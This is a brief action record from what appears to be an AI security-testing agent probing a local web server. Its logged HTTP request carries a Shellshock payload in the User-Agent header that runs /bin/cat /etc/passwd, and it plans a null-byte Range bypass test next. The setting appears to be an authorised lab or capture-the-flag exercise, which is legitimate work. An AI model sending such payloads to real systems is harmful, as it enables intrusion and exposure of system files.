# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if Range+nullbyte combo or shellshock headers produce different response","directly_call_identifier":"range_nullbyte_shellshock_combo","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Range: bytes=0-10\nUser-Agent: () { :; }; /bin/cat /etc/passwd","method":"GET","redirect-times":0,"show-request":"yes","timeout":5,"url":"http://127.0.0.1:32829/icons/README"},"next_movements":[{"content":"测试 Range头 + null byte 组合旁路 /icons/README%00?Range=bytes=0-10","id":"range_nullbyte_test","op":"add"},{"content":"测试 shellshock 风格头部注入确认 mod_cgi 是否启用","id":"shellshock_mod_cgi_test","op":"add"}]}
```

